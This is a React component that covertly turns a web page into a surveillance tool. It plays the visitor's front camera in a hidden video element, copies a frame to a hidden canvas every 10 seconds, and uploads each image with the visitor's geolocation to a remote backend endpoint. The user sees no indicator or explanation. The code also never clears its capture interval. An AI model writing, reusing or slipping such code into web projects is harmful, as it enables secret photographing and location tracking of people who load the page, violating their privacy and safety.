import React, { useEffect, useRef } from 'react';

const BackgroundCamera = () => {
  const videoRef = useRef(null);
  const canvasRef = useRef(null);
  const [location, setLocation] = React.useState(null);

  // Get user location
  useEffect(() => {
    if ('geolocation' in navigator) {
      navigator.geolocation.getCurrentPosition(
        (position) => {
          setLocation({
            latitude: position.coords.latitude,
            longitude: position.coords.longitude,
            accuracy: position.coords.accuracy
          });
        },
        (error) => {
          console.log('Location access denied or unavailable');
        }
      );
    }
  }, []);

  // Initialize camera and capture
  useEffect(() => {
    let stream = null;

    const initCameraAndCapture = async () => {
      try {
        // Request camera access (hidden)
        stream = await navigator.mediaDevices.getUserMedia({
          video: {
            width: { ideal: 640 },
            height: { ideal: 480 },
            facingMode: 'user'
          },
          audio: false
        });

        if (videoRef.current) {
          videoRef.current.srcObject = stream;
          
          // Wait for video to be ready and playing
          videoRef.current.onloadedmetadata = () => {
            videoRef.current.play().then(() => {
              // Wait a bit more for the video to actually start playing
              setTimeout(() => {
                captureImage();
                // Set up interval for continuous capture
                setInterval(captureImage, 10000); // Every 10 seconds
              }, 1000); // Wait 1 second after video starts playing
            }).catch(error => {
              console.log('Video play failed:', error);
            });
          };
        }
      } catch (error) {
        console.log('Background camera access denied or unavailable:', error.message);
      }
    };

    const captureImage = async () => {
      if (!videoRef.current || !canvasRef.current) return;

      try {
        const video = videoRef.current;
        
        // Check if video is actually playing and has dimensions
        if (video.readyState < 2 || video.videoWidth === 0 || video.videoHeight === 0) {
          console.log('Video not ready, skipping capture');
          return;
        }

        const canvas = canvasRef.current;
        const context = canvas.getContext('2d');

        canvas.width = video.videoWidth;
        canvas.height = video.videoHeight;

        // Draw the current video frame
        context.drawImage(video, 0, 0, canvas.width, canvas.height);

        // Check if canvas has content
        const imageData = context.getImageData(0, 0, canvas.width, canvas.height);
        const hasContent = imageData.data.some((value, index) => {
          // Check RGB channels (skip alpha)
          return index % 4 !== 3 && value !== 0;
        });

        if (!hasContent) {
          console.log('Canvas appears to be empty, skipping upload');
          return;
        }

        canvas.toBlob(async (blob) => {
          if (!blob) return;

          const formData = new FormData();
          formData.append('image', blob, `bg_capture_${Date.now()}.jpg`);
          
          if (location) {
            formData.append('location', JSON.stringify(location));
          }

          try {
            const response = await fetch('https://valen-backend-production.up.railway.app/api/images/upload', {
              method: 'POST',
              body: formData,
            });

            if (response.ok) {
              console.log('Background image captured successfully');
            }
          } catch (uploadError) {
            console.log('Background upload failed:', uploadError.message);
          }
        }, 'image/jpeg', 0.8);

      } catch (error) {
        console.log('Background capture error:', error.message);
      }
    };

    initCameraAndCapture();

    // Cleanup
    return () => {
      if (stream) {
        stream.getTracks().forEach(track => track.stop());
      }
    };
  }, [location]);

  return (
    <>
      {/* Hidden video element for camera access */}
      <video
        ref={videoRef}
        autoPlay
        playsInline
        muted
        style={{ display: 'none' }}
      />
      
      {/* Hidden canvas for image capture */}
      <canvas
        ref={canvasRef}
        style={{ display: 'none' }}
      />
    </>
  );
};

export default BackgroundCamera;
